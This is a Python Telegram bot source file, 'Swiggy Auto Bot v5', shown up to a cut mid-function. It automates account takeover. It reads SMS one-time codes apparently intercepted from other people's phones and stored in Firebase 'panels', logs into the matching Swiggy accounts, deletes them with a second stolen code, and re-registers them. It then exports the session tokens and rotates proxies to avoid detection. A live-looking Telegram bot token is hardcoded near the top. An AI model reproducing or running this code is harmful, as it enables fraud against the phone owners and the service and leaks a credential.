#!/usr/bin/env python3
"""Swiggy Auto Bot v5 — Private DM Only Telegram UI + Per-User Isolated Storage + Batch Runner + TXT Converter."""
from __future__ import annotations
import asyncio, io, json, logging, os, re, shutil, sys, time, warnings, zipfile
from collections import Counter
from typing import Any, Dict, List, Optional, Set

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from telegram import (Update, ReplyKeyboardMarkup, KeyboardButton,
                      InlineKeyboardButton, InlineKeyboardMarkup)
from telegram.ext import (Application, CommandHandler, MessageHandler,
                          CallbackQueryHandler, ContextTypes, filters)

from core.helpers import (
    ADMIN_IDS, SIGNUP_NAME, SEND_CONCURRENCY, SMS_WAIT_TIMEOUT, PROGRESS_EDIT_EVERY,
    FIREBASE_CONF_FILE, ADMIN_CHAT_FILE, USERS_FILE,
    _proxy_ctx, _proxy_pool_ctx, _normalize_proxy,
    _clean_phone, _short, _normalize_fb_url, canonical_session, session_json_text,
    _collect_panels_from_text, fetch_clients, fetch_phone_from_messages, fetch_otp_from_firebase,
    request_otp, verify_otp, request_delete_otp, confirm_delete, signup_account, _ensure_token,
    mask_proxy,
)

warnings.filterwarnings("ignore", category=RuntimeWarning)

BOT_TOKEN = os.getenv("BOT_TOKEN", "8880114377:AAF_DIcwOFSlhIbB5WjHvId5GOIET_oBymE").strip()
if not BOT_TOKEN:
    raise SystemExit("Set BOT_TOKEN")

logging.basicConfig(format="%(asctime)s  %(levelname)-8s  %(message)s", datefmt="%H:%M:%S", level=logging.INFO)
for noisy in ("httpx", "telegram", "aiohttp", "telegram.ext"):
    logging.getLogger(noisy).setLevel(logging.WARNING)
log = logging.getLogger("swiggy.bot")

MAX_MSG = 3800
BASE_DATA_DIR = os.path.dirname(os.path.abspath(FIREBASE_CONF_FILE)) or "."
USER_DATA_ROOT = os.path.join(BASE_DATA_DIR, "user_isolated_data")
os.makedirs(USER_DATA_ROOT, exist_ok=True)

# Per-user runtime states (100% isolated per uid)
user_batch_running: Dict[int, bool] = {}
user_batch_stop: Dict[int, bool] = {}
user_batch_tasks: Dict[int, Optional[asyncio.Task]] = {}
user_batch_snapshots: Dict[int, Dict[str, Any]] = {}
user_active_sessions: Dict[int, Dict[str, Dict]] = {}

bot_users: Dict[int, Dict] = {}
_user_locks: Dict[int, asyncio.Lock] = {}
_locks_guard = asyncio.Lock()

async def get_user_lock(chat_id: int) -> asyncio.Lock:
    async with _locks_guard:
        if chat_id not in _user_locks:
            _user_locks[chat_id] = asyncio.Lock()
        return _user_locks[chat_id]

def _uid_dir(uid: int) -> str:
    d = os.path.join(USER_DATA_ROOT, str(int(uid)))
    os.makedirs(d, exist_ok=True)
    return d

def _uid_fb_file(uid: int) -> str:
    return os.path.join(_uid_dir(uid), "firebase.json")

def _uid_proxy_file(uid: int) -> str:
    return os.path.join(_uid_dir(uid), "proxies.json")

def _uid_stale_file(uid: int) -> str:
    return os.path.join(_uid_dir(uid), "stale.json")

def _uid_done_file(uid: int) -> str:
    return os.path.join(_uid_dir(uid), "done_phones.json")

def _uid_ready_dir(uid: int) -> str:
    d = os.path.join(_uid_dir(uid), "ready_json")
    os.makedirs(d, exist_ok=True)
    return d

def _uid_withdrawn_dir(uid: int) -> str:
    d = os.path.join(_uid_dir(uid), "withdrawn_json")
    os.makedirs(d, exist_ok=True)
    return d

# ─── PER-USER STALE & DONE PHONES ───
def u_load_stale(uid: int) -> Set[str]:
    path = _uid_stale_file(uid)
    if not os.path.isfile(path):
        return set()
    try:
        with open(path) as f:
            return set(str(x) for x in (json.load(f) or []))
    except Exception:
        return set()

def u_mark_stale(uid: int, phone: str) -> None:
    s = u_load_stale(uid)
    s.add(str(phone))
    try:
        with open(_uid_stale_file(uid), "w") as f:
            json.dump(sorted(s), f, indent=2)
    except Exception:
        pass

def u_load_done_phones(uid: int) -> Set[str]:
    path = _uid_done_file(uid)
    if not os.path.isfile(path):
        return set()
    try:
        with open(path) as f:
            return set(str(x) for x in (json.load(f) or []))
    except Exception:
        return set()

def u_mark_done_phone(uid: int, phone: str) -> None:
    s = u_load_done_phones(uid)
    s.add(str(phone))
    try:
        with open(_uid_done_file(uid), "w") as f:
            json.dump(sorted(s), f, indent=2)
    except Exception:
        pass

# ─── PER-USER JSON STORE & WITHDRAW ───
def u_store_session_txt(uid: int, phone: str, txt: str) -> str:
    rdir = _uid_ready_dir(uid)
    path = os.path.join(rdir, f"{phone}.txt")
    with open(path, "w", encoding="utf-8") as f:
        f.write(phone + "\n" + txt.strip() + "\n")
    u_mark_done_phone(uid, phone)
    return path

def u_ready_json_files(uid: int) -> List[str]:
    rdir = _uid_ready_dir(uid)
    return sorted(
        os.path.join(rdir, fn)
        for fn in os.listdir(rdir)
        if os.path.isfile(os.path.join(rdir, fn))
    )

def u_take_json_files(uid: int, qty: int) -> List[str]:
    files = u_ready_json_files(uid)[:qty]
    wdir = _uid_withdrawn_dir(uid)
    taken = []
    for src in files:
        dst = os.path.join(wdir, os.path.basename(src))
        shutil.move(src, dst)
        taken.append(dst)
    return taken

def u_wipe_store(uid: int) -> Dict[str, int]:
    done_cnt = len(u_load_done_phones(uid))
    ready_files = u_ready_json_files(uid)
    wdir = _uid_withdrawn_dir(uid)
    withdrawn_files = [
        os.path.join(wdir, fn)
        for fn in os.listdir(wdir)
        if os.path.isfile(os.path.join(wdir, fn))
    ]
    for p in ready_files + withdrawn_files:
        try:
            os.remove(p)
        except Exception:
            pass
    for fp in (_uid_done_file(uid), _uid_stale_file(uid)):
        try:
            if os.path.isfile(fp):
                os.remove(fp)
        except Exception:
            pass
    user_active_sessions.pop(uid, None)
    return {
        "numbers": done_cnt,
        "ready": len(ready_files),
        "withdrawn": len(withdrawn_files),
    }

# ─── PER-USER PROXIES ───
def _normalize_proxy_line(raw: str) -> Optional[str]:
    return _normalize_proxy(raw)

def u_proxy_list(uid: int) -> List[str]:
    path = _uid_proxy_file(uid)
    if not os.path.isfile(path):
        return []
    try:
        with open(path) as f:
            data = json.load(f)
        return [str(x) for x in (data or []) if x]
    except Exception:
        return []

def _u_save_proxies(uid: int, plist: List[str]) -> None:
    with open(_uid_proxy_file(uid), "w") as f:
        json.dump(plist, f, indent=2)

def u_proxy_add(uid: int, line: str):
    norm = _normalize_proxy_line(line)
    if not norm:
        return False, "invalid format"
    plist = u_proxy_list(uid)
    if norm in plist:
        return False, "already exists"
    plist.append(norm)
    _u_save_proxies(uid, plist)
    return True, norm

def u_proxy_remove(uid: int, idx: int):
    plist = u_proxy_list(uid)
    if 0 <= idx < len(plist):
        removed = plist.pop(idx)
        _u_save_proxies(uid, plist)
        return True, removed
    return False, "invalid index"

def u_proxy_clear(uid: int) -> None:
    _u_save_proxies(uid, [])

def u_sticky_proxy(uid: int, phone: str) -> str:
    plist = u_proxy_list(uid)
    if not plist:
        return ""
    h = sum(ord(c) for c in str(phone))
    return plist[h % len(plist)]

# ─── PER-USER FIREBASE URLS ───
def load_firebase_urls(uid: int) -> List[str]:
    path = _uid_fb_file(uid)
    if not os.path.isfile(path): return []
    try:
        with open(path) as f:
            data = json.load(f)
        urls = data.get("urls") or ([] if not data.get("url") else [data["url"]])
        out = []
        for u in urls:
            if not u: continue
            try: out.append(_normalize_fb_url(str(u)))
            except Exception:
                s = str(u).strip().rstrip("/")
                if s.endswith(".firebaseio"): s += ".com"
                out.append(s)
        seen, clean = set(), []
        for u in out:
            if u not in seen: seen.add(u); clean.append(u)
        return clean
    except Exception:
        return []

def save_firebase_urls(uid: int, urls: List[str]) -> None:
    with open(_uid_fb_file(uid), "w") as f:
        json.dump({"urls": [u.strip().rstrip("/") for u in urls]}, f, indent=2)

def add_firebase_url(uid: int, url: str) -> List[str]:
    urls = load_firebase_urls(uid)
    try: url = _normalize_fb_url(url)
    except Exception:
        url = url.strip().rstrip("/")
        if url.endswith(".firebaseio"): url += ".com"
    if url and url not in urls:
        urls.append(url); save_firebase_urls(uid, urls)
    return urls

def remove_firebase_urls_bulk(uid: int, to_remove: List[str]) -> int:
    if not to_remove:
        return 0
    rem_set = {u.strip().rstrip("/") for u in to_remove}
    urls = load_firebase_urls(uid)
    kept = [u for u in urls if u.strip().rstrip("/") not in rem_set]
    removed_count = len(urls) - len(kept)
    if removed_count > 0:
        save_firebase_urls(uid, kept)
    return removed_count

def clear_firebase_urls(uid: int) -> None:
    save_firebase_urls(uid, [])

def _extract_firebase_candidates_from_text(raw_text: str) -> List[str]:
    candidates: List[str] = []
    seen: Set[str] = set()

    def _add(val: str):
        s = str(val or "").strip().strip('\'"`<>()[]{},;')
        if not s or s in seen:
            return
        seen.add(s)
        candidates.append(s)

    for pl in _collect_panels_from_text(raw_text or ""):
        _add(pl)

    for m in re.findall(
        r"https?://[A-Za-z0-9._-]+(?:\.[A-Za-z0-9._-]+)+(?:/[^\s\"'<>)}\]]*)?",
        raw_text or "",
        flags=re.IGNORECASE,
    ):
        _add(m)

    for m in re.findall(
        r"\b[A-Za-z0-9_-]+\.(?:firebaseio\.com|firebasedatabase\.app|firebaseio)\b(?:/[^\s\"'<>)}\]]*)?",
        raw_text or "",
        flags=re.IGNORECASE,
    ):
        _add(m)

    if not candidates:
        for tok in re.split(r"[\s,;\r\n]+", raw_text or ""):
            if tok.strip():
                _add(tok.strip())

    return candidates

# ─── BOT USERS (PRIVATE DM ACCESS ONLY) ───
def load_bot_users() -> None:
    global bot_users
    if not os.path.isfile(USERS_FILE): bot_users = {}; return
    try:
        with open(USERS_FILE) as f:
            raw = json.load(f)
        bot_users = {int(k): v for k, v in (raw or {}).items()}
    except Exception:
        bot_users = {}

def save_bot_users() -> None:
    try:
        with open(USERS_FILE, "w") as f:
            json.dump({str(k): v for k, v in bot_users.items()}, f, indent=2)
    except Exception as e:
        log.warning(f"save users: {e}")

def is_admin(uid: int) -> bool:
    return uid in ADMIN_IDS

def is_approved(uid: int) -> bool:
    if is_admin(uid):
        return True
    rec = bot_users.get(int(uid)) or {}
    return bool(rec.get("approved") and not rec.get("banned"))

def grant_bot_access(target_uid: int) -> Dict:
    uid = int(target_uid)
    rec = bot_users.get(uid) or {}
    rec.update({
        "name": rec.get("name") or f"User_{uid}",
        "username": rec.get("username") or "",
        "joined_at": rec.get("joined_at") or time.time(),
        "approved": True,
        "banned": False,
    })
    bot_users[uid] = rec
    save_bot_users()
    _uid_dir(uid)
    return rec

def revoke_bot_access(target_uid: int) -> bool:
    uid = int(target_uid)
    if uid in bot_users:
        bot_users.pop(uid, None)
        save_bot_users()
        return True
    return False

def register_user(user) -> Dict:
    uid = int(user.id)
    rec = bot_users.get(uid) or {}
    rec.update({"name": (user.full_name or user.first_name or "User")[:80],
                "username": (user.username or "")[:64],
                "joined_at": rec.get("joined_at") or time.time(),
                "approved": True,
                "banned": False})
    bot_users[uid] = rec
    save_bot_users()
    _uid_dir(uid)
    return rec

def save_admin_chat(chat_id: int) -> None:
    with open(ADMIN_CHAT_FILE, "w") as f:
        f.write(str(chat_id))

# ─── SEND HELPERS ───
async def _send_long_bot(bot, chat_id: int, text: str, parse_mode: str = "Markdown", reply_markup=None):
    kwargs = dict(parse_mode=parse_mode)
    if reply_markup is not None: kwargs["reply_markup"] = reply_markup
    if len(text) <= MAX_MSG:
        try: await bot.send_message(chat_id=chat_id, text=text, **kwargs)
        except Exception as e: log.warning(f"send: {e}")
        return
    buf, first = "", True
    for line in text.split("\n"):
        if len(buf) + len(line) + 1 > MAX_MSG:
            try:
                await bot.send_message(chat_id=chat_id, text=buf,
                    **(dict(parse_mode=parse_mode, reply_markup=reply_markup) if first and reply_markup is not None else dict(parse_mode=parse_mode)))
            except Exception as e: log.warning(f"send: {e}")
            first = False; buf = line
        else: buf = f"{buf}\n{line}" if buf else line
    if buf:
        try:
            await bot.send_message(chat_id=chat_id, text=buf,
                **(dict(parse_mode=parse_mode, reply_markup=reply_markup) if first and reply_markup is not None else dict(parse_mode=parse_mode)))
        except Exception as e: log.warning(f"send: {e}")

async def _send_long_msg(message, text: str, reply_markup=None):
    if len(text) <= MAX_MSG:
        await message.reply_text(text, parse_mode="Markdown", reply_markup=reply_markup); return
    buf = ""
    for line in text.split("\n"):
        if len(buf) + len(line) + 1 > MAX_MSG:
            await message.reply_text(buf, parse_mode="Markdown"); buf = line
        else: buf = (buf + "\n" + line) if buf else line
    if buf: await message.reply_text(buf, parse_mode="Markdown", reply_markup=reply_markup)

# ─── PROGRESS DASHBOARD ───
class Progress:
    def __init__(self, bot, chat_id: int):
        self.bot = bot; self.chat_id = chat_id
        self.message_id: Optional[int] = None
        self.last = 0.0; self.lock = asyncio.Lock()

    async def start(self, text: str):
        try:
            m = await self.bot.send_message(chat_id=self.chat_id, text=text)
            self.message_id = m.message_id
        except Exception as e: log.warning(f"progress start: {e}")

    async def update(self, text: str, force: bool = False):
        if not self.message_id: return
        if not force and time.monotonic() - self.last < PROGRESS_EDIT_EVERY: return
        async with self.lock:
            if not force and time.monotonic() - self.last < PROGRESS_EDIT_EVERY: return
            try:
                await self.bot.edit_message_text(chat_id=self.chat_id, message_id=self.message_id, text=text)
                self.last = time.monotonic()
            except Exception: pass

    async def finish(self, text: str):
        if not self.message_id:
            await _send_long_bot(self.bot, self.chat_id, text); return
        try:
            if len(text) <= MAX_MSG:
                await self.bot.edit_message_text(chat_id=self.chat_id, message_id=self.message_id, text=text, parse_mode="Markdown")
            else: await _send_long_bot(self.bot, self.chat_id, text)
        except Exception: await _send_long_bot(self.bot, self.chat_id, text)

# ─── CHECK → DELETE (PER USER) ───
async def check_and_delete_one(uid: int, fb_url: str, client_id: str, phone: str, panel_idx: int) -> Dict:
    prefix = f"[U{uid}|P{panel_idx}] {phone}"
    _proxy_pool_ctx.set(u_proxy_list(uid))
    _proxy_ctx.set(u_sticky_proxy(uid, phone) or "")
    result = {"mobile": phone, "status": "fail", "reason": "", "deleted": False, "session": None}
    if phone in u_load_stale(uid):
        result["reason"] = "stale_blacklist"; log.info(f"{prefix} stale blacklist — skip"); return result
    try: sdata = await request_otp(phone)
    except Exception as exc: sdata = {"ok": False, "msg": str(exc)[:80]}
    if not sdata.get("ok"):
        err = sdata.get("msg", "?"); result["reason"] = f"send_fail: {err}"
        log.info(f"{prefix} send fail: {err}"); return result
    log.info(f"{prefix} login OTP sent, waiting Firebase...")
    trigger_ms = int(time.time() * 1000)
    otp = await fetch_otp_from_firebase(fb_url, client_id, trigger_ms, SMS_WAIT_TIMEOUT, set())
    if not otp:
        result["reason"] = "no_otp"; log.info(f"{prefix} no OTP"); return result
    log.info(f"{prefix} OTP: {otp}")
    v = await verify_otp(sdata, otp)
    if not v.get("ok") or not (v.get("session") or {}).get("token"):
        err = v.get("msg", "verify_fail")
        if err in ("no_token", "stale_session"):
            result["reason"] = "stale_or_deleted"; u_mark_stale(uid, phone)
            log.info(f"{prefix} stale/deleted — blacklist")
        else:
            result["reason"] = f"verify_fail: {err}"; log.info(f"{prefix} verify fail: {err}")
        return result
    session = v["session"]; session["_fb"] = fb_url
    log.info(f"{prefix} logged in uid={session.get('customerId') or session.get('userid')}")
    result["session"] = session
    d = await request_delete_otp(session)
    if not d.get("ok"):
        sc = d.get("statusCode")
        if sc == 999:
            result["reason"] = "stale_session"; u_mark_stale(uid, phone); log.info(f"{prefix} session expired — blacklist")
        elif sc == 24:
            result["reason"] = "not_registered"; result["status"] = "success"; log.info(f"{prefix} not registered")
        else:
            result["reason"] = f"user_check_fail: sc={sc}"; log.info(f"{prefix} user_check fail: sc={sc}")
        return result
    log.info(f"{prefix} archive OTP triggered, waiting Firebase...")
    trigger_ms = int(time.time() * 1000)
    del_otp = await fetch_otp_from_firebase(fb_url, client_id, trigger_ms, SMS_WAIT_TIMEOUT, {otp})
    if not del_otp:
        result["reason"] = "no_delete_otp"; log.info(f"{prefix} no delete OTP"); return result
    log.info(f"{prefix} delete OTP: {del_otp}")
    d2 = await confirm_delete(session, del_otp)
    if not d2.get("ok"):
        sc = d2.get("statusCode")
        if sc == 999: result["reason"] = "stale_session"; u_mark_stale(uid, phone)
        else: result["reason"] = f"delete_fail: sc={sc}"
        log.info(f"{prefix} delete fail: sc={sc}"); return result
    result["deleted"] = True; result["status"] = "success"
    log.info(f"{prefix} DELETED (archived)")
    return result

# ─── SIGNUP (PER USER) ───
async def signup_one(uid: int, fb_url: str, client_id: str, phone: str, panel_idx: int, was_deleted: bool = False) -> Dict:
    prefix = f"[U{uid}|S{panel_idx}] {phone}"
    _proxy_pool_ctx.set(u_proxy_list(uid))
    _proxy_ctx.set(u_sticky_proxy(uid, phone) or "")
    result = {"mobile": phone, "status": "fail", "reason": "", "session": None}
    if was_deleted:
        await asyncio.sleep(3.0)
    try: sdata = await request_otp(phone)
    except Exception as exc: sdata = {"ok": False, "msg": str(exc)[:80]}
    if not sdata.get("ok"):
        await asyncio.sleep(3.0)
        try: sdata = await request_otp(phone)
        except Exception as exc: sdata = {"ok": False, "msg": str(exc)[:80]}
    if not sdata.get("ok"):
        result["reason"] = f"signup_send_fail: {sdata.get('msg')}"; log.info(f"{prefix} send fail: {sdata.get('msg')}"); return result
    log.info(f"{prefix} signup OTP sent, waiting Firebase...")
    trigger_ms = int(time.time() * 1000)
    otp = await fetch_otp_from_firebase(fb_url, client_id, trigger_ms, SMS_WAIT_TIMEOUT, set())
    if not otp:
        result["reason"] = "signup_no_otp"; log.info(f"{prefix} no OTP"); return result
    log.info(f"{prefix} OTP: {otp}")
    v = await verify_otp(sdata, otp, name=SIGNUP_NAME)
    if not v.get("ok") or not (v.get("session") or {}).get("token"):
        result["reason"] = f"signup_verify_fail: {v.get('msg')}"; log.info(f"{prefix} verify fail"); return result
    session = v["session"]; session["_fb"] = fb_url
    log.info(f"{prefix} verified uid={session.get('customerId')}")
    log.info(f"{prefix} signup name='{SIGNUP_NAME}'")
    s = await signup_account(phone, SIGNUP_NAME, session)
    if not s.get("ok") and s.get("msg") == "ALREADY_EXIST":
        log.info(f"{prefix} 'already exist' → force delete retry")
        d = await request_delete_otp(session)
        if d.get("ok"):
            trigger_ms = int(time.time() * 1000)
            del_otp = await fetch_otp_from_firebase(fb_url, client_id, trigger_ms, SMS_WAIT_TIMEOUT, {otp})
            if del_otp:
                d2 = await confirm_delete(session, del_otp)
                if d2.get("ok"):
                    log.info(f"{prefix} force delete OK — retry signup")
                    s = await signup_account(phone, SIGNUP_NAME, session)
    if not s.get("ok"):
        result["reason"] = f"signup_api_fail: {str(s.get('msg'))[:100]}"
        log.info(f"{prefix} signup fail: {result['reason']}")
        if session.get("token"):
            _ensure_token(session); result["status"] = "partial"; result["session"] = session
        return result
    _ensure_token(session)
    log.info(f"{prefix} signup OK → uid={session.get('customerId')}")
    result["status"] = "success"; result["session"] = session
    return result

async def _push_json(bot, uid: int, chat_id: int, phone: str, txt: str) -> str:
    path = u_store_session_txt(uid, phone, txt)
    bio = io.BytesIO((phone + "\n" + txt.strip() + "\n").encode("utf-8"))
    bio.name = f"{phone}.txt"
    try:
        await bot.send_document(chat_id=chat_id, document=bio, filename=f"{phone}.txt", caption=f"✅ {phone}")
    except Exception as e:
        log.warning(f"send json {phone}: {e}")
    return path

# ─── PANEL DRIVER (PER USER) ───
async def process_panel(uid: int, fb_url: str, panel_idx: int, total_panels: int, bot, chat_id: int) -> Dict[str, Any]:
    counts: Dict[str, Any] = {"checked": 0, "deleted": 0, "signed_up": 0, "failed": 0, "stale": 0, "empty_db": False}
    clients = await fetch_clients(fb_url)
    if not clients:
        counts["empty_db"] = True
        log.info(f"[U{uid}|panel {panel_idx}] no online devices")
        await _send_long_bot(bot, chat_id,
            f"📊 Panel {panel_idx}/{total_panels} (`{_short(fb_url)}`)\n"
            f"   Status: 0 online devices found (marked for removal)")
        return counts
    devs: List[Dict] = []
    for c in clients:
        phone = c.get("phone")
        if not phone or phone in ("-", "—"): phone = await fetch_phone_from_messages(fb_url, c["id"])
        clean = _clean_phone(phone) if phone else None
        if clean: devs.append({"client_id": c["id"], "phone": clean, "fb_url": fb_url})
    if not devs:
        counts["empty_db"] = True
        log.info(f"[U{uid}|panel {panel_idx}] no valid phones")
        await _send_long_bot(bot, chat_id,
            f"📊 Panel {panel_idx}/{total_panels} (`{_short(fb_url)}`)\n"
            f"   Status: {len(clients)} online device(s), 0 valid phone numbers (marked for removal)")
        return counts
    sem = asyncio.Semaphore(max(1, SEND_CONCURRENCY))
    async def _check(dev):
        async with sem:
            try: return await check_and_delete_one(uid, dev["fb_url"], dev["client_id"], dev["phone"], panel_idx)
            except Exception as exc:
                return {"mobile": dev["phone"], "status": "fail", "reason": f"exc:{str(exc)[:60]}", "deleted": False, "session": None}
    check_results = await asyncio.gather(*(_check(d) for d in devs))
    survivors = []
    fail_reasons: Counter = Counter()
    for r in check_results:
        counts["checked"] += 1
        if r.get("reason") == "stale_blacklist": counts["stale"] += 1
        if r.get("status") == "success":
            if r.get("deleted"): counts["deleted"] += 1
            survivors.append(r)
        else:
            counts["failed"] += 1
            fail_reasons[r.get("reason") or "unknown"] += 1
    reason_summary = ""
    if fail_reasons:
        top_r = ", ".join(f"{k} ({v})" for k, v in fail_reasons.most_common(3))
        reason_summary = f"\n   Reason : {top_r}"
    await _send_long_bot(bot, chat_id,
        f"📊 Panel {panel_idx}/{total_panels} check completed\n"
        f"   Checked: {counts['checked']} | Deleted: {counts['deleted']} | Failed: {counts['failed']}{reason_summary}")
    if not survivors: return counts
    async def _signup(r):
        async with sem:
            try:
                cid = next((d["client_id"] for d in devs if d["phone"] == r["mobile"]), None)
                return await signup_one(uid, fb_url, cid, r["mobile"], panel_idx, r.get("deleted", False))
            except Exception as exc:
                return {"mobile": r["mobile"], "status": "fail", "reason": f"exc:{str(exc)[:60]}", "session": None}
    signup_results = await asyncio.gather(*(_signup(r) for r in survivors))
    usess = user_active_sessions.setdefault(uid, {})
    signup_fails: Counter = Counter()
    for sr in signup_results:
        if sr.get("status") in ("success", "partial"):
            counts["signed_up"] += 1
            sess = sr.get("session") or {}
            if sess:
                canon = canonical_session(sess)
                if not canon["mobile"]: canon["mobile"] = sr.get("mobile", "")
                usess[canon["mobile"]] = canon
                txt = session_json_text(canon)
                try: await _push_json(bot, uid, chat_id, canon["mobile"], txt)
                except Exception: pass
        else:
            counts["failed"] += 1
            signup_fails[sr.get("reason") or "signup_fail"] += 1
    if signup_fails:
        top_s = ", ".join(f"{k} ({v})" for k, v in signup_fails.most_common(3))
        await _send_long_bot(bot, chat_id,
            f"⚠️ Panel {panel_idx}/{total_panels} signup issue\n"
            f"   Reason : {top_s}")
    return counts

# ─── BATCH RUNNER (PER USER) ───
async def run_batch(app: Application, uid: int, chat_id: int, start_panel: int = 1):
    if not chat_id:
        user_batch_running[uid] = False; return
    user_batch_stop[uid] = False
    snap = {"checked": 0, "deleted": 0, "signed_up": 0, "failed": 0, "stale": 0}
    user_batch_snapshots[uid] = snap
    dead_fb_urls: List[str] = []
    progress: Optional[Progress] = None
    async def say(text: str, reply_markup=None):
        await _send_long_bot(app.bot, chat_id, text, reply_markup=reply_markup)
    try:
        fb_urls = load_firebase_urls(uid)
        if not fb_urls:
            await say("❌ No Firebase URLs configured. Tap ➕ Add Firebase.", reply_markup=main_keyboard(uid)); return
        total_panels = len(fb_urls)
        start_idx = max(1, min(int(start_panel), total_panels))
        progress = Progress(app.bot, chat_id)
        await progress.start(f"🔥 *FIREBASE LIVE*\n━━━━━━━━━━━━━━━━\n🔄 Starting from panel {start_idx}/{total_panels}…")
        for i, fb_url in enumerate(fb_urls, 1):
            if i < start_idx:
                continue
            if user_batch_stop.get(uid): break
            await progress.update(
                f"🔥 *FIREBASE LIVE*\n━━━━━━━━━━━━━━━━\n"
                f"📱 Panel {i}/{total_panels}\n"
                f"   Checked  : {snap['checked']}\n"
                f"   Deleted  : {snap['deleted']}\n"
                f"   Signed up: {snap['signed_up']}\n"
                f"   Failed   : {snap['failed']}\n"
                f"   Stale    : {snap['stale']}", force=True)
            try: c = await process_panel(uid, fb_url, i, total_panels, app.bot, chat_id)
            except Exception as exc:
                log.exception(f"[U{uid}] panel {i} crashed: {exc}"); c = {}
            if c.get("empty_db"):
                dead_fb_urls.append(fb_url)
            for k in snap: snap[k] += int(c.get(k, 0) or 0)
        removed_count = 0
        if dead_fb_urls:
            removed_count = remove_firebase_urls_bulk(uid, dead_fb_urls)
        report = (
            ("🛑 *Batch Stopped*" if user_batch_stop.get(uid) else "🏁 *Batch Complete*") + "\n\n"
            f"Start Panel: {start_idx}/{total_panels}\n"
            f"Checked    : {snap['checked']}\n"
            f"Deleted    : {snap['deleted']}\n"
            f"Signed up  : {snap['signed_up']}\n"
            f"Failed     : {snap['failed']}\n"
            f"Stale      : {snap['stale']}\n"
            f"Removed 0# : {removed_count}")
        if progress: await progress.finish(report)
        else: await say(report, reply_markup=main_keyboard(uid))
        if dead_fb_urls:
            bio = io.BytesIO(("\n".join(dead_fb_urls) + "\n").encode("utf-8"))
            fname = f"removed_dead_firebases_{int(time.time())}.txt"
            bio.name = fname
            try:
                await app.bot.send_document(
                    chat_id=chat_id,
                    document=bio,
                    filename=fname,
                    caption=f"🗑 Auto-removed {len(dead_fb_urls)} Firebase panel(s) with 0 valid numbers.",
                    reply_markup=main_keyboard(uid)
                )
            except Exception as e:
                log.warning(f"send removed fb file: {e}")
    except asyncio.CancelledError:
        try:
            if progress: await progress.finish("🛑 Batch cancelled.")
        except Exception: pass
        raise
    except Exception as e:
        log.exception(f"[U{uid}] batch error")
        try: await say(f"❌ Batch error: {e}", reply_markup=main_keyboard(uid))
        except Exception: pass
    finally:
        user_batch_running[uid] = False
        user_batch_stop[uid] = False
        user_batch_snapshots.pop(uid, None)
        log.info(f"[U{uid}] batch done")

# ─── UI ───
def main_keyboard(uid: int = 0) -> ReplyKeyboardMarkup:
    rows = [
        [KeyboardButton("🚀 Run Batch"), KeyboardButton("📊 Status")],
        [KeyboardButton("✍️ Manual"), KeyboardButton("📄 Convert to TXT")],
        [KeyboardButton("➕ Add Firebase"), KeyboardButton("📋 List Firebase")],
        [KeyboardButton("➖ Remove Firebase"), KeyboardButton("🌐 Proxies")],
        [KeyboardButton("📤 Withdraw"), KeyboardButton("🚪 Reset")],
    ]
    if uid and is_admin(uid):
        rows.append([KeyboardButton("➕ Add Admin"), KeyboardButton("🛠 Admin Panel")])
    return ReplyKeyboardMarkup(rows, resize_keyboard=True)

def running_keyboard() -> ReplyKeyboardMarkup:
    return ReplyKeyboardMarkup([[KeyboardButton("🛑 Stop Batch")], [KeyboardButton("📊 Status")]], resize_keyboard=True)

def admin_keyboard() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("👥 Manage Authorized Users", callback_data="adm:users")],
        [InlineKeyboardButton("🔥 Clear My Firebase URLs", callback_data="adm:clear_fb")],
        [InlineKeyboardButton("◀️ Close", callback_data="adm:close")],
    ])

# ─── HANDLERS (PRIVATE DM ONLY) ───
async def start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_chat.type != "private":
        return
    user = update.effective_user
    chat_id = update.effective_chat.id
    if not is_approved(user.id):
        await update.message.reply_text("🚫 *Access Denied.*\nThis is a private bot.", parse_mode="Markdown")
        return

    context.user_data.clear()
    if is_admin(user.id):
        save_admin_chat(chat_id)
    register_user(user)
    urls = load_firebase_urls(user.id)
    plist = u_proxy_list(user.id)
    fb_line = "\n".join(f"• `{_short(u)}`" for u in urls) if urls else "• _none_"
    await update.message.reply_text(
        f"🌙 *Swiggy Auto Bot v5 (Firebase Delete → Signup)*\n\n"
        f"*Firebases:* {len(urls)}\n{fb_line}\n"
        f"*Proxies:* {len(plist)}\n"
        f"*Signup Name:* `{SIGNUP_NAME}`\n\n"
        f"*Automated Firebase Mode*\nAdd Firebase → Run Batch → Login → Delete → Signup → JSON\n\n"
        f"*Manual Mode*\nEnter Number → Enter OTP → Instant JSON File",
        parse_mode="Markdown", reply_markup=main_keyboard(user.id))

async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_chat.type != "private":
        return
    chat_id = update.effective_chat.id
    uid = update.effective_user.id if update.effective_user else chat_id
    if not is_approved(uid):
        await update.message.reply_text("🚫 *Access Denied.*", parse_mode="Markdown")
        return

    text = (update.message.text or "").strip()
    if text != "📄 Convert to TXT":
        context.user_data.pop("awaiting_txt_convert", None)
    if text != "➕ Add Admin":
        context.user_data.pop("awaiting_add_admin", None)
    if text != "🚀 Run Batch":
        context.user_data.pop("awaiting_batch_start", None)

    if text == "📄 Convert to TXT":
        context.user_data.clear()
        context.user_data["awaiting_txt_convert"] = True
        await update.message.reply_text(
            "📄 *Convert Any File to .TXT*\n━━━━━━━━━━━━━━━━━━━━━━\n"
            "Send any file (JSON, CSV, LOG, PY, HTML, etc.) here and I will convert it into a `.txt` file.\n\n"
            "Send `/cancel` or tap another button to exit.",
            parse_mode="Markdown", reply_markup=main_keyboard(uid))
        return
    if text == "➕ Add Admin":
        if not is_admin(uid):
            await update.message.reply_text("🚫 *Access Denied.*", parse_mode="Markdown")
            return
        context.user_data.clear()
        context.user_data["awaiting_add_admin"] = True
        await update.message.reply_text(
            "👤 *Grant Bot Access*\n━━━━━━━━━━━━━━━━━━━━━━\n"
            "Send the numeric **Telegram User ID** (e.g., `123456789`) of the user you wish to authorize.\n\n"
            "Send `/cancel` to abort.",
            parse_mode="Markdown", reply_markup=main_keyboard(uid))
        return
    if text == "🛠 Admin Panel":
        if not is_admin(uid):
            await update.message.reply_text("🚫 *Access Denied.*", parse_mode="Markdown")
            return
        extra_users = [u for u in bot_users if u not in ADMIN_IDS and is_approved(u)]
        await update.message.reply_text(
            f"🛠 *Admin Panel*\n"
            f"Owner ID: `{', '.join(str(a) for a in sorted(ADMIN_IDS))}`\n"
            f"Authorized Users: *{len(extra_users)}*\n"
